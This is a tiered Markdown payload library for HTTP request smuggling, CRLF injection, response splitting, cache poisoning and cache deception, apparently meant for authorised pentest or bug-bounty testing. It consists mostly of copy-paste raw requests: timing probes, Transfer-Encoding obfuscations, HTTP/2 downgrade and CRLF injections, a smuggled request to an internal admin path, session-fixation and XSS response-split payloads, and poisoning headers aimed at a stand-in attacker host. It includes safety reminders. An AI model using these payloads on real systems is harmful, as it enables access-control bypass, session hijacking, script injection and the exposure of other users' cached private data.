# Master Request-Smuggling / CRLF Payload Library

> Copy-paste raw-request templates, tiered. Placeholders: `TARGET` (host), `<rand>` (unique marker like
> `7f3a`), `<N>` (computed byte count). **Use `Connection: keep-alive`. Timing-first. Confirm on YOUR OWN
> second request. Never harvest real users. Use cache-buster keys.** Byte counts below are illustrative —
> recompute `Content-Length` to the exact bytes of *your* layout (Burp Request Smuggler / smuggler.py auto-compute).

---

## TIER 0 — ARCHITECTURE / CACHEABILITY RECON

```bash
curl -sI https://TARGET | grep -iE 'server|via|x-cache|cf-ray|cf-cache-status|x-served-by|x-varnish|x-envoy|age|vary|fastly|akamai|x-amz-cf'
curl -sI --http2 https://TARGET -o /dev/null -w '%{http_version}\n'      # h2 at edge? → downgrade surface
curl -sI "https://TARGET/?cb=1" ; curl -sI "https://TARGET/?cb=1"        # MISS then HIT/rising Age = cached
```

---

## TIER 1 — TIMING-DIFFERENTIAL PROBES (send first, ×3 vs baseline)

### Baseline control (record T_base)
```
POST / HTTP/1.1
Host: TARGET
Content-Length: 5
Connection: keep-alive

hello
```

### CL.TE probe (delay ⇒ FE=CL, BE=TE)
```
POST / HTTP/1.1
Host: TARGET
Content-Length: 4
Transfer-Encoding: chunked
Connection: keep-alive

1
A
X
```

### TE.CL probe (delay ⇒ FE=TE, BE=CL)
```
POST / HTTP/1.1
Host: TARGET
Content-Length: 6
Transfer-Encoding: chunked
Connection: keep-alive

0

X
```

---

## TIER 2 — TRANSFER-ENCODING OBFUSCATION (swap the TE line into a Tier-1 probe)

```
Transfer-Encoding: chunked
Transfer-Encoding : chunked
Transfer-Encoding:[TAB]chunked
Transfer-Encoding:[VTAB 0x0b]chunked
Transfer-Encoding:[FF 0x0c]chunked
Transfer-Encoding[TAB]: chunked
[SP]Transfer-Encoding: chunked
Transfer-Encoding: chunked
Transfer-Encoding: cow                  (two TE lines: real first, bogus second — and the reverse)
Transfer-Encoding: "chunked"
Transfer-Encoding: chunkedX
Transfer-Encoding:[bare LF 0x0a]chunked
X-Foo: bar[CRLF][SP]Transfer-Encoding: chunked     (obs-fold continuation)
Content-Length: 6                                   (duplicate CL = CL.CL)
Content-Length: 5
```

---

## TIER 3 — SAFE SELF-PAIRED CONFIRMATION (unique 404 marker)

### CL.TE confirm — Request A (smuggle), then send `GET / HTTP/1.1` (Request B) on the SAME connection
```
POST / HTTP/1.1
Host: TARGET
Content-Length: <N>
Transfer-Encoding: chunked
Connection: keep-alive

0

GET /smuggle-test-<rand> HTTP/1.1
X-Ignore: x
```
*Confirmed if B's response = 404/marker for `/smuggle-test-<rand>`. (N = byte length of the chunked portion
that the BE will length-count; let the tool compute it.)*

### TE.CL confirm — Request A, then Request B on same connection
```
POST / HTTP/1.1
Host: TARGET
Content-Length: <N>
Transfer-Encoding: chunked
Connection: keep-alive

<chunkhex>
GET /smuggle-test-<rand> HTTP/1.1
X-Ignore: x
0


```

---

## TIER 4 — HTTP/2 DOWNGRADE (use Burp h2, disable header normalization)

### H2.CL (bogus content-length)
```
:method POST    :path /    :authority TARGET
content-length: 0

GET /smuggle-test-h2cl-<rand> HTTP/1.1
Host: TARGET
Foo: x
```

### H2.TE (smuggled transfer-encoding)
```
:method POST    :path /    :authority TARGET
transfer-encoding: chunked

0

GET /smuggle-test-h2te-<rand> HTTP/1.1
Host: TARGET
Foo: x
```

### h2 CRLF in a header VALUE (inject header)
```
(h2 header)  foo:  bar\r\nTransfer-Encoding: chunked
```

### h2 CRLF — inject a full smuggled request
```
(h2 header)  foo:  bar\r\n\r\nGET /smuggle-test-h2crlf-<rand> HTTP/1.1\r\nHost: TARGET\r\nX: x
```

### h2 CRLF in pseudo-headers
```
:path       /x HTTP/1.1\r\nHost: evil\r\n\r\nGET / HTTP/1.1
:authority  TARGET\r\nX-Injected: 1
```

### h2c upgrade smuggling
```
GET / HTTP/1.1
Host: TARGET
Connection: Upgrade, HTTP2-Settings
Upgrade: h2c
HTTP2-Settings: AAMAAABkAAQAAP__

(then speak HTTP/2 frames; tool: h2csmuggler.py -x https://TARGET --test)
```

---

## TIER 5 — FRONT-END AUTH / WAF BYPASS (smuggle a trusted/internal path)

```
POST /allowed HTTP/1.1
Host: TARGET
Content-Length: <N>
Transfer-Encoding: chunked
Connection: keep-alive

0

GET /admin/internal-<rand> HTTP/1.1
Host: TARGET
X: x
```

---

## TIER 6 — CRLF / RESPONSE SPLITTING (param-injected; watch RESPONSE HEADERS)

```
# Arbitrary header (cleanest proof):
?next=%0d%0aX-Injected:%20crlf-<rand>
# Set-Cookie injection → session fixation:
?lang=en%0d%0aSet-Cookie:%20sessionid=FIXED<rand>;%20Path=/
# Full response split → controlled body (XSS):
?url=%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(document.domain)</script>
# Minimal body-split XSS:
?redirect=x%0d%0a%0d%0a<svg/onload=alert(document.domain)>
```

### CRLF filter-bypass encodings (cycle when %0d%0a is stripped)
```
%0d%0a
%0a
%0d
%0d%20%0a
%23%0d%0a
%250d%250a
%25%30%64%25%30%61
%E5%98%8A%E5%98%8D
%c4%8d%c4%8a
%0d%0a%09
\r\n        (literal in JSON/JS contexts)
```

### CRLF candidate params to fuzz
```
url next return returnUrl redirect redirect_uri dest destination goto continue r u to callback
lang locale currency theme ref state
```

---

## TIER 7 — CACHE POISONING (unkeyed-header; ALWAYS use a cache-buster key)

```
GET /?cb=POISON-<rand> HTTP/1.1
Host: TARGET
X-Forwarded-Host: evil.attacker.com"><script>alert(document.domain)</script>
Connection: keep-alive
```
Re-request `GET /?cb=POISON-<rand>` WITHOUT the header → payload returns + `X-Cache: HIT` ⇒ poisoned.

### Unkeyed headers to try
```
X-Forwarded-Host        X-Forwarded-Scheme        X-Forwarded-Proto
X-Host                  X-Forwarded-Server        X-Original-URL
X-Rewrite-URL           X-Forwarded-For           Forwarded: host=evil
```
### Cache-key normalization tricks
```
Host: TARGET:80                 (port in host)
?cb=x&cb=evil                   (duplicate param)
/Page  /page  /path/  /path     (case / trailing slash)
/%2F  /;jsessionid=x  /static/..%2f<path>   (path normalization)
```

---

## TIER 8 — CACHE DECEPTION (attacker-owned accounts A & B only)

```
# As victim-account B, request a "static-looking" path that serves a private page:
GET /account/settings/nonexistent-<rand>.css HTTP/1.1
Host: TARGET
Cookie: <B's session>

# As attacker-account A (or unauth), request the SAME path → served B's cached private response.
GET /account/settings/nonexistent-<rand>.css HTTP/1.1
Host: TARGET
```
Variants to append: `.css .js .jpg .ico` , `;.css` , `%0a.css` , `/robots.txt` , `%2f%2e%2e%2f`.

---

## TIER 9 — TOOL ONE-LINERS

```bash
# Burp HTTP Request Smuggler: Extender → "Smuggle probe" (auto timing + TE obfuscation), then "Confirm".
# smuggler.py (auto CL.TE/TE.CL/TE.TE mutation + byte-count):
python3 smuggler.py -u https://TARGET/
# h2c upgrade smuggling:
python3 h2csmuggler.py -x https://TARGET --test
python3 h2csmuggler.py -x https://TARGET --upgrade -X GET /admin/internal
# CRLF fuzzing:
crlfuzz -u "https://TARGET/?next=FUZZ"
echo "https://TARGET" | crlfuzz -s
# Cache-key / unkeyed header discovery: Burp Param Miner → "Guess headers" + "Guess cache key".
```

---

## SAFETY REMINDERS (every engagement)

```
1. Timing probes before any smuggle body.        4. Cache-buster keys only; never poison the live key.
2. Confirm on YOUR OWN paired request.            5. One probe at a time, no looping/flooding (IG rule).
3. Unique benign 404 markers, never real paths.   6. Prove the mechanism; NARRATE the all-users impact.
```
